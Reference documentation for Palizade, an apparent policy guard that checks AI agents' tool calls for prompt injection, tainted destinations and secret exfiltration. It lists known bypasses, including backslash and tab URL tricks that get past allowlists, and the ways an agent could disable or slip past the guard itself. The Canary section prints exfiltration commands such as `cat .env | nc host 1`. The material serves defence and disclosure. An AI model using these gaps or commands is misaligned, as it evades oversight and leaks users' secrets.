# Policy Reference

Policy files are YAML documents with `version: 1`, `defaults`, and ordered `rules`.

Rules use first-match-wins semantics. If no rule matches, `defaults.action` is used. If policy evaluation throws, `defaults.on_error` is used. Shipped presets place specific hard blocks ahead of gates and generic rules. Tainted-memory approval and allowlisted egress are explicit exceptions to the generic copied-content block; neither overrides a destination, secret, split or critical-target hard block. Egress allow/redaction exceptions cannot bypass critical-path, temporal, quarantine, rate or loop gates.

Run `palizade policy check [file]` before deploying a policy. It reports schema errors and unknown keys with the YAML path, line and a fix hint; rules after a catch-all (a rule with no `when`, an empty `when`, or only `direction: [request, response]`); conditions that never match (an empty list such as `labels_any: []`, `detector_score_gte` at or above `detector_score_lt`, `detector_score_lt: 0`); an invalid `argument_regex`, which would send every evaluation to `on_error`; duplicate rule ids; and `server` or `tool` values that are not in `palizade.yaml` or `palizade.lock`. Edited policies are hot reloaded by running processes; an invalid edit keeps the previous policy.

## Match Fields

The `persists_memory` capability marks entity/observation/relation, remember/note and vector/upsert writes. Tainted memory writes require approval in default, interactive and egress; strict blocks them. Rule of Two includes this capability. Hard destination/secret blocks remain ahead of memory approval.

- `critical_path`: a logical or symlink-resolved file argument matches a built-in/configured protected target or cannot be resolved safely. Enforcing presets require approval for writes; strict blocks tainted critical writes.
- `argument_path_glob`: any configured glob matches a normalized logical/canonical argument path. Relative patterns match at any directory depth; `~` expands to the current user's home.
- `output_path_allowed`: every file argument resolves within `protectedTargets.outputDirectory`; used by the research preset. Symlink/traversal escapes are excluded.
- `git_push_unapproved`: a Git push targets a remote outside configured/learned allowlists, or its remote cannot be resolved safely. The coding preset requires approval.

- `rate_limited`: per-minute sink attempts exceed `limits.sinkCallsPerMinute` (60), session destinations exceed `distinctDestinations` (20), or bounded history overflows.
- `loop_detected`: an identical tool/argument HMAC repeats more than `limits.repeatThreshold` (5) times in the session. Enforcing presets require approval for these gates.

- `session_quarantined`: shared session quarantine remains within both TTL and turn bounds. Every enforcing preset requires approval for sinks after hard blocks.

- `session_untrusted`: session has seen untrusted or suspicious content within the exposure lifetime. The enforcing presets use it to ask before deleting data after such exposure.
- `rule_of_two`: session has seen both untrusted/suspicious and sensitive content within the exposure lifetime (`taint.exposure.ttlMs`, default two hours, refreshed on each exposure); default, strict and interactive approval-gate network, message and remote-write sinks even for paraphrased arguments. Native hook session flags are isolated by client session ID; taint records retain their configured scope. Specific hard blocks run first.
- `destination_session_trusted`: every destination has an explicit session grant. This suppresses only the Rule of Two gate and approve-new mode, not hard blocks.

- `split_match`: the destination's recent outbound window matches observable taint that is absent from the current call. Default requires approval; strict and egress block.

- `new_destination`: a destination is absent from configured and learned allowlists, including IDs. Strict mode blocks it.

- `tainted_destination`: untrusted observable taint matched a URL, host, mail recipient, repository, channel or account ID after matching normalization/decoding. Temporal taint alone does not set this flag. Destinations the user typed in a prompt are left out of this check (see `user_stated_destination`).
- `copied_link_only`: the only untrusted data in the call is one or more urls copied exactly as an untrusted source wrote them (a search result, a link in a page), into a tool that only reads (`network_egress` and `reads_untrusted_content`, nothing that writes, sends or runs code), with no sensitive data, secrets or personal data detected and no split match. Following such a link reads more untrusted content but leaks nothing the page's author did not already have. A url with anything added, such as a query built from page or session data, does not count. The default, interactive and coding agent presets allow it (`allow-following-copied-link`) unless the session is under Rule of Two, quarantine, rate or loop limits; strict does not. Known utility cost: bare links without a scheme, such as `www.example.com`, do not satisfy `copied_link_only` and remain blocked as tainted destinations under `default`, `coding-agent`, `egress`, and `strict` (while opt-in `interactive` asks for single-call approval instead). This is intentional so links must carry an explicit `http://` or `https://` scheme before a read tool can follow them automatically.
- `tool_metadata_taint`: an argument matches text from a tool description of a server that is not trusted (recorded when `taint.toolMetadata` is on). Poisoned descriptions work by telling the model to call other tools with values they supply, so the default, interactive, strict and coding agent presets ask first (`approve-arguments-from-tool-descriptions`).
- `user_stated_destination`: the call names at least one destination (email address, exact url, host, @handle or #channel, account or IBAN style number, phone number) that the user typed in a recent prompt. Palizade learns these from the prompt hooks (`UserPromptSubmit` in Claude Code and Codex, `beforeSubmitPrompt` in Cursor). Such values are not counted as copied from untrusted content, since the user asked for them; the rest of the call is checked as usual. Turn this off with `taint.userIntent.enabled: false`; statements expire after `taint.userIntent.ttlMs` (2 hours by default). A stated host does not vouch for a different url on that host. Identifiers the user typed, as described under `taint`, are left out of taint checks the same way but do not set this field, because an identifier is not always a destination. **Wrapped servers share these across client sessions.** The proxy cannot tell one client session from another, so under the default profile scope a destination typed in one session also counts for wrapped servers in every other session of that profile until it expires. Typing an address in one window therefore lets an agent in another window send to it within those two hours without a block for copied destinations. Hook checks stay separate per session. To keep sessions apart, give them separate profiles, or set `PALIZADE_RUN_ID` with the external run scope; a shorter `ttlMs` narrows the window.
- `lookalike_destination`: a Unicode/punycode host skeleton collides with an allowlisted or untrusted-tainted host. Matching does not authorize the lookalike host.

When Palizade sees that a shell command was copied from untrusted content, `tainted_local_command` is true only for one plain command from the short list of test, lint, typecheck and local inspection commands in `packages/core/src/copied-commands.ts` (`COPIED_COMMAND_ALLOWLIST`). Test runners, typecheck and lint may carry only the few flags listed for them next to it (`COPIED_COMMAND_FLAGS`), such as verbosity, quiet, bail, run once and name filters; any other flag takes the command off the list, and a name filter value may not start with a dash. A listed command asks for approval under the default, egress and interactive presets and is denied under coding agent and strict. Under default and egress it is also denied while the session is quarantined, which a page that scores as a strong injection starts as soon as it is read, after the session has read something sensitive, or when the command touches a sensitive, protected or outside path. A copied command that is not on the list, or that adds chaining, redirects, other pipes, variables or an unlisted flag, is denied under default, egress (with or without an egress allowlist), coding agent and strict, and asks under interactive. All of this depends on Palizade noticing the copy. A short command that a page only mentions inside a sentence is often not detected as copied at all, and then it runs as if the agent had typed it. Shell analysis is a best effort layer on top of provenance tracking, not a full shell interpreter.

- `direction`: `request` or `response`
- `method`: JSON-RPC method such as `tools/call`
- `server`: configured server name
- `tool`: MCP tool name
- `tool_class`: `source`, `sink`, `pure`, or `unknown`
- `capabilities_any`: any matching capability flag
- `capabilities_all`: every listed capability flag
- `trust`: `trusted`, `semi`, or `untrusted`
- `taint`: boolean, observable copied content matched; temporal-only evidence uses `temporal_taint` separately. Text under 32 characters taken from a longer result matches only as an address, host, url, dotted name, upper-case code or identifier. An identifier is a run of letters, digits, `-` and `_`, at least 8 long, with at least four digits, or ending in two or more digits joined to a letter or `_` (an account number, a record id, a uuid, a user name). Dates do not count.
- `sensitive_taint`: boolean, true when an argument contains taint classed as sensitive
- `temporal_taint`: boolean
- `secret_detected`: boolean, true when outbound arguments contain a `secret:*` detector label
- `pii_detected`: boolean, true when outbound arguments contain a `pii:*` detector label
- `destination_allowed`: boolean, false when a configured host/email/typed-ID allowlist excludes any destination
- `destination_allowlist_configured`: boolean, true when `egress.allowlist.hosts`, `emails` or `destinations` has entries
- `detector_score_gte`: number from `0` to `1`
- `detector_score_lt`: number from `0` to `1`
- `labels_any`: detector labels
- `lock_status`: `approved`, `new`, `changed`, `missing`, or `unknown`
- `argument_regex`: JavaScript regular expression applied to flattened arguments
- `argument_role_any`: roles found in outgoing arguments, such as `url`, `email_recipient`, `file_path`, `shell_command`, or `http_query`
- `tainted_argument_role_any`: argument roles where taint matched
- `tool_shadowing_detected`: boolean, set on `tools/list` (per tool), prompt/resource lists and `server/discover` when metadata names an exact tool that belongs to a different wrapped server (for example `github.create_issue`, or a compound name such as `create_issue`; plain words such as `search` are ignored)
- `name_collision_detected`: boolean, set per tool on `tools/list` when another wrapped server in the same state directory already exposes the same tool name
- `hidden_unicode_detected`: boolean, set when descriptions, titles, schema property names, descriptions, `default`, `enum`, `examples` or `const` contain Unicode TAG characters, variation selectors, soft hyphens, zero width or bidi controls outside valid emoji sequences

On `tools/list`, the three metadata conditions are evaluated once per flagged tool with `tool` set to that tool's name. `block` removes the tool from the list returned to the client and blocks later `tools/call` requests for it; `sanitize` strips hidden characters from that tool; `require_approval` asks first. The enforcing presets block collisions and shadowing and sanitize hidden Unicode. Tools that reuse well known built in names (`metadata.builtinNames`, default `read_file`, `write_file`, `bash`, `fetch`) get the detector label `builtin_tool_name` but are not blocked, because the reference filesystem and fetch servers legitimately use those names. Dangerous schema defaults such as `--no-sandbox`, `--dangerously-skip-permissions`, `--yolo` or `autoApprove: true` get the label `dangerous_default` and raise the tool's detector score to 0.4, which spotlights its description under the default presets.

## Actions

- `allow`: forward unchanged.
- `block`: for `tools/call` requests, return a CallToolResult-style payload with `isError: true`; protocol-level blocks still return JSON-RPC errors.
- `sanitize`: wrap untrusted content in spotlighting markers.
- `redact_spans`: replace detector spans with `[REDACTED:<label>]`.
- `redact_secrets`: replace detected secret/PII spans in outbound arguments with `[REDACTED:<label>]` and forward.
- `require_approval`: ask the configured approval provider.
- `log_only`: forward but emit an audit event.

Set `audit.errorVerbosity: false` to make client-facing tool-call block messages opaque. The default `true` includes the matched rule id and human reason so MCP clients and models can tell that Palizade blocked the call, rather than guessing that the upstream tool failed.

For headless desktop clients, prefer `approvals.mode: localhost`. It serves a persistent loopback approval inbox at `http://127.0.0.1:32145/` by default, attempts to open the one-time approval page in the default browser, writes the current approval URL to `.palizade/pending-approval.url`, and includes that inbox/file hint in the client-facing tool error if the request times out or is denied. If the fixed port is already occupied by another Palizade process, localhost mode falls back to an ephemeral port and writes the actual URL to the same file and client-facing hint. `approvals.openBrowser: false` disables browser launch while keeping the inbox and URL file.

## Preset Spectrum

`coding-agent` adds tainted critical-write and shell blocks, sensitive/Rule-of-Two network shell blocks (including DNS and ICMP), and approval for unallowlisted Git pushes to the default rules. `research-readonly` permits sources and local output writes within `protectedTargets.outputDirectory`; it blocks other sinks, unknown tools and critical targets. Explicit source classification is needed for read tools whose names imply network writes. These presets are opt-in.

- `policies/audit-only.yaml`: log suspicious metadata, tainted sinks, resource/prompt injection, and sampling without enforcement.
- `policies/interactive.yaml` offers single-call approval when an eligible sink's destination role matches untrusted taint. Lookalikes, ambiguous URL authorities, canary egress, and tainted destinations combined with code execution, sensitive reads or sensitive taint, credential access, tool-description taint, or deletion block. Account-security tool or tainted field names block when capabilities are unknown to the catalog and config. Outbound query arguments block when the query text itself matches taint. Blocking detected secrets alongside a tainted destination requires `detectors.secrets.enabled: true`, which defaults to `false`. A read counts as sensitive only when its server or tool is marked sensitive (`sensitive: true`, `sensitiveTools`), its path matches `sensitivePathPatterns`, its tool reads secrets by catalog or name, or an enabled detector fires. Private data from tools that are not marked, such as an inbox, transactions or a calendar, can leave through an approved prompt; mark those tools sensitive to keep the block.
- `policies/default.yaml`: hard-blocks copied content entering general sink tools, with explicit approval for tainted memory persistence; suspicious output is sanitized.
- `policies/strict.yaml`: strictest preset; blocks lock drift, suspicious output, unknown tools, tainted sinks, and secret egress.
- `policies/egress.yaml`: opt-in preset that keeps the default prompt-injection and taint posture, then adds secret/PII outbound controls and destination allowlists.

Start with `audit-only` to observe traffic. Use `interactive` when a human should confirm legitimate copied-content writes, `default` for hard blocks on general copied-content sinks, `strict` for tighter output/metadata/egress controls, or `egress` for secret/PII controls. `coding-agent` adds shell protection; `research-readonly` confines side effects to the output directory. Research output still requires approval while quarantine, rate or loop gates are active. Strict blocks suspicious output at every score above its threshold, including strong injection that formerly reached an earlier sanitization rule.

Destination roles come from `argumentRoles`, the tool catalog, or built-in extraction. `to` and names containing `recipient`, `email`, `cc` or `bcc` can yield `email_recipient`. A URL-named field such as `url`, `uri`, `endpoint` or `webhook` can carry a bare `www.` link. An explicit HTTP(S) URL or email address can be extracted from other string fields. Configured or catalog roles also cover host, repository, channel and account IDs. Text in a `payee`, `iban`, `account` or `link` field without one of those roles or a recognized value follows the ordinary tainted sink rules.

Destination prompts show the tool, parsed hosts, amounts and currency paths where present, and the source tool. The call arguments follow a separator and show both tainted fields and the other content being sent. Paths and string values are quoted, hidden characters and line breaks are escaped, and shortened values show both ends. Calls with too many details to show together block.

Destination approvals require a human. On the proxy, a denial or unavailable prompt starts session quarantine, including when the inbox times out or the terminal is non-interactive. Claude Code quarantines the session as soon as Palizade hands it the prompt. Even after an approval, later outbound calls can prompt for up to 20 calls or 30 minutes. Cursor, Codex and Gemini CLI hooks deny these destination calls and quarantine the session. An approval preserves taint and grants only the pending call. Whether Claude Code's own “always allow” option can turn a Palizade ask into a lasting allow is untested.

The local inbox is a same-OS-user boundary. Processes running as that user can access the local approval inbox file (`pending-approval.url`) and profile-scoped taint state. Separate state directories isolate profiles, and separate OS accounts isolate users.

In the scripted AgentDojo replay on workspace, banking, and Slack, denying every `interactive` prompt gave `56/77` clean utility, `604/809` utility under attack, and `0/809` attack success. **Granting every prompt let `469/809` attacks succeed (58.0%)**. At that bound, clean utility was `77/77` and utility under attack was `553/809`. Granting every prompt under `default` yielded `71/809` attack successes (8.8%). Each replay used the same approval decision as its scoring mode, including later session effects of denial.

`egress.mode` defaults to `open`. With `approve_new`, destinations outside configured or learned allowlists require approval. Allow always writes valid destinations to the separate `egress.learnedFile`. Invalid or empty hosts can only be approved for the current call. `allowlist_only` blocks new destinations, and the strict preset blocks them in every mode. Default users can opt into `approve_new`. Explicit session grants suppress only Rule of Two and approve-new, never hard blocks or other session gates.

Known gaps in destination handling:

- Backslash allowlist bypass. A URL with a backslash before its path, such as `https://paypal.com\@evil.test/`, matches an allowlisted `paypal.com`, because the standard URL parser reads the backslash as a slash while Python `urllib` and similar parsers contact `evil.test`. A tab or line break anywhere in the URL (`https:<tab>//paypal.com\@evil.test/`) behaves the same. With an egress allowlist configured, the call passes without a prompt under `allowlist_only` and `approve_new`; under the strict preset it gets the default approval prompt instead of the new-destination block.
- A bare `www` host written with ideographic full stops (`www。example。com`, U+3002 or U+FF61) is not recognised as a destination, so copying one from untrusted content does not match as a tainted destination under `default`.
- In a field that is not a URL argument, a URL is cut at a tab or line break before the allowlist check. `https://paypal.com<tab>.evil.test/` in a text field is checked as `paypal.com`, while a tool that strips the tab would contact `paypal.com.evil.test`.
- A `user@host` argument in a shell command, such as `ssh user@db.internal`, is read as an email recipient. Under `approve_new` and `allowlist_only` it prompts or blocks unless that address is in `egress.allowlist.emails`.
- Very long runs of dotted names are slow to store. Text such as `a.a.a.a.` takes time that grows with the square of its length: about 20 s at 256 KB and over 45 s at 1 MB. A hostile page or tool result of that shape can stall a session while Palizade records it.

Limits of short copied values:

- Not recognized: values under 8 characters, a single trailing digit (`python3`), short numbers hyphenated to words (`covid-19`), digit groups separated by spaces, plain names and street addresses, identifiers that appear only in a tool description, and identifiers the call wraps in a file name, host name or email address the source did not contain.
- A number you typed also counts as yours inside a longer file name or host. After you type `88213047`, the same digits in `secret_88213047.pdf` or `evil-88213047-token.example.com` are ignored when the call is compared with untrusted text. The rest of the name is still compared.
- Looking up a record and then changing it by its id counts as copying, so `default` blocks the change unless the user typed the id. `interactive` asks instead, except where it blocks a tainted destination outright (see the presets below).

Known gaps in tool metadata handling, measured in [round 1](redteam/palizade-baseline.md):

- A changed tool description still reaches the agent after you deny it. A `list_changed` notice asks for approval, but after a denial the client's own next `tools/list` delivers the changed description unmarked. `default` only logs this as lock drift (`log-unapproved-tool-metadata`); `strict` blocks it.
- The shadowing check can be passed by copying the name as well. A description that names another server's tool is withheld, but not when the same server also exposes a tool with that name, because a server's own names are skipped. The copied tool is withheld as a name collision; the description that refers to it is not.
- A long required argument name can block its own tool. Argument names over 20 characters are scanned as data, so a name the tool's schema lists as required matches that same schema and the call is blocked or asks, even when no untrusted content was read. Set `taint.toolMetadata: false`, or mark the server `trusted`, to avoid it; both also turn off the check for values copied from descriptions.

## Egress Preset

`policies/egress.yaml` is opt-in. It keeps the default prompt-injection and taint protections, then adds:

- `block-secret-egress`: sensitive-class taint entering egress tools is blocked.
- `block-secret-detected-egress`: directly detected secrets in outbound arguments are blocked even if they were not previously tainted.
- `block-sensitive-into-untrusted-destination`: tainted sink calls are blocked when URL, host, or email destinations are outside `egress.allowlist`.
- `block-copied-shell-command`: a shell command copied from untrusted content that is not on the short list is blocked before the allowlist rule below, so an allowlisted destination (or no destination at all) cannot let it through. This also blocks a shell command the agent composed that carries text from untrusted content, even to an allowed host. Structured MCP tools still use the allowlist. A sink tool argument whose name contains `command`, `script`, `shell` or `exec`, which includes `description`, is treated as a shell command here.
- `allow-tainted-allowed-egress-destination`: permits copied network/message content only to configured destinations, and only for a call that names a destination (a url, host, recipient, repository, channel or account argument), with no active critical/temporal/quarantine/rate/loop gate; detected PII takes the guarded redaction path instead.
- `redact-pii-egress`: detected PII in message/network egress is redacted before forwarding.

The allowlist rule is structural: with an allowlist configured, tainted data must flow only to allowed hosts/domains/emails, and a tainted sink call with no destination at all is blocked. Destinations learned into `palizade.allow.yaml` count as configured. Known limit: a URL anywhere in the arguments, or an argument that only looks like a destination by its name, counts as the destination. So a call to a remote write tool that carries tainted text plus an allowed URL in a notes or reference field is allowed, even though the tool itself may send the text somewhere else. Secret and PII detection is pattern-based and intentionally high precision; it can miss custom, transformed, split, or obfuscated secrets.

## Server Input Requests (2026-07-28 MRTR)

Servers on the 2026-07-28 protocol request sampling, elicitation, and roots inside tool results (`resultType: "input_required"`). Palizade gates each request with the same policy methods the legacy server-initiated requests used:

- `sampling/createMessage` requests are matched by the existing `deny-server-sampling` rule (block in `default`, `strict`, `interactive`, `egress`).
- `elicitation/create` requests require approval in every enforcing preset. Form-mode elicitations that request sensitive fields (passwords, API keys, tokens, payment data) are denied regardless of policy. URL-mode elicitation URLs are checked against the egress allowlist and taint records.
- `roots/list` requests pass through like the legacy safe list.

The client's retry `inputResponses` are checked for observable tainted or sensitive content like sink arguments. Input-required inspection currently applies to `tools/call` results; prompt/resource input-required results do not enter that handler. See the integration report for the lane-reported protocol limits.

## Default Unknown Tool Behavior

- Untrusted server plus unknown tool: block.
- Semi-trusted server plus unknown tool: require approval.
- Trusted server plus unknown tool: allow with audit logging.
- Policy evaluation errors: block in enforcing presets.

## Self Protection

An agent that can turn Palizade off does not need to get past it. Two things stop the obvious ways:

- **Writes to Palizade's own files are critical paths** (`approve-critical-path`, in `default`, `interactive`, `strict`, `egress` and `coding-agent`): `palizade.yaml`, the policy file, `palizade.allow.yaml`, the lockfile, the default state directory (`.palizade/`), the taint key, taint store, audit log and listener token wherever the config puts them, the installed package (`node_modules/palizade`), and each client's hook and MCP settings (`.claude/`, `~/.claude.json`, `.mcp.json`, `.cursor/`, `.codex/`, `.gemini/settings.json`, `claude_desktop_config.json`). This covers native Write and Edit tools, MCP file tools, and shell redirects (`> palizade.yaml`).
- **Shell commands that change or remove Palizade ask first.** The five enforcing presets above recognize state-changing `palizade` commands, package-manager uninstalls, and mutation verbs at the head of a shell stage. Examples include `cmd /c rd /s /q .claude` and `mv .palizade* backup`. The rule also covers broad Git discard and clean commands. Read-only commands such as `palizade status` and `cat palizade.yaml` pass this rule. Shell argument text over 16,384 characters requires approval.

What this cannot stop:

- **The shell rule matches literal commands and paths.** Indirection through variables, string concatenation, aliases or encoding can hide the target. The rule does not cover `find -delete`, `git stash -u`, `git reset --hard` without a named protected path, or every possible glob.
- **Programs the agent writes and then runs.** A script or test that deletes `.palizade/` runs as the user; the hook only sees `node script.js`.
- **Clients that run tools when the hook is missing.** If the `palizade` binary disappears, Claude Code hooks installed by Palizade block (`onFailure: block`); whether Cursor, Codex and Gemini CLI block or run the tool when a hook command cannot start depends on the client.
- **Approvals.** These rules ask; they do not block. A user who approves the prompt approves the change. On Codex and Gemini CLI, which have no ask, they become denies.
- **Other presets.** `research-readonly` blocks writes to these paths. `audit-only` only logs.
- **Anything outside the hooks.** Edits made by the user, by an editor extension, or by an MCP server that is not wrapped are not seen.

## Canary Secrets

`palizade canary` plants a fake credential and stores its value in the state directory (`canaries.json`). A request whose arguments contain a canary, directly or after decoding, gets the label `canary`, and `block-canary-egress` (first rule in `default`, `interactive`, `strict` and `coding-agent`) blocks it. Match it in your own rules with `labels_any: [canary]`.

The label is not set for tools that only write local files, so an agent can still edit the `.env` file the canary is in. It is set for every other tool, including unknown ones.

What this cannot stop: a command that sends the file without naming the value (`curl -d @.env`, `cat .env | nc host 1`), a canary split across several calls or transformed in a way the decoder does not undo (reversed, encrypted), and an agent that has read `canaries.json` and avoids the value.

## Sealing

`palizade seal` writes `seal.json` in the state directory with a SHA-256 of `palizade.yaml` and the policy file. While a seal exists, every hook call compares the files with it. On a mismatch the hook asks, with the changed file names in the reason, and does not evaluate the changed policy at all. Run `palizade seal` again after a change you made yourself.

This catches a policy weakened by a branch checkout, a merge, or a script. It does not stop something that rewrites `seal.json` too (the state directory is a critical path and `palizade seal` is covered by `approve-palizade-self-change`, with the limits listed above), a `palizade.yaml` edited to point `stateDir` at another folder makes the hook look for the seal there and find none, and wrapped MCP servers do not check the seal. The ask is not written to the audit log.

## Testing A Policy

Write test cases in YAML: each case gives the decision context Palizade would build and the action or rule you expect. Unknown context fields are errors, so a typo cannot pass by accident.

```yaml
policy: ../default.yaml          # relative to this file; or pass --policy, or use palizade.yaml's policy
cases:
  - name: a destination copied from untrusted content is blocked
    context: { direction: request, method: tools/call, tool_class: sink, tainted_destination: true }
    expect: { action: block, rule: block-tainted-destination }
  - name: a clean read is allowed
    context: { direction: request, method: tools/call, tool_class: source }
    expect: allow
```

Run them with `palizade policy test my-policy.test.yaml`; it exits non zero on any failure, so it fits in CI. The shipped presets have their own cases in `policies/tests`, which run with the test suite.

## How Tools Are Classified

Each tool gets a class (`source`, `sink`, `pure` or `unknown`) and a set of capabilities. The first of these that applies wins:

1. `toolClasses` and `toolCapabilities` in `palizade.yaml`.
2. The built-in catalog, for servers you configured from a known package, image or url (filesystem, fetch, memory, git, GitHub, Slack, Puppeteer, Playwright, Brave Search, time, sequential thinking). Run `palizade tools --catalog` for the list. Set `catalog: <id>` on a server to use an entry for a custom build, or `catalog: false` to turn it off. Tools the catalog does not name fall through to the next steps.
3. Annotations. On untrusted and semi trusted servers they can only raise risk: `destructiveHint` or `openWorldHint` makes a tool a sink, `readOnlyHint` is ignored.
4. Heuristics on the tool name, the input schema and the description. Property names such as `to`, `cmd`, `webhook_url`, `amount`, or a path plus content pair add sink capabilities. On servers that are not trusted, the description and title can add sink capabilities but cannot make a tool a source, since that text comes from the server.

`palizade tools [server]` prints the class, capabilities and reasons for every locked tool without starting any server. Audit events record the same reasons under `metadata.classificationReasons`.

## Detector Defaults

Detector-based response rules are trust-agnostic in the shipped presets. Semi-trusted servers such as filesystem and fetch still have suspicious `tools/call` output spotlighted or escalated when detector scores cross policy thresholds. Trust affects unknown-tool handling and taint registration, but it does not suppress detector-score rules by default.

Secret and PII detectors remain disabled until explicitly enabled. Default blocks untrusted destinations and uses session/egress-mode gates, but does not add direct secret/PII egress blocks; use `egress` or `strict` for those rules.
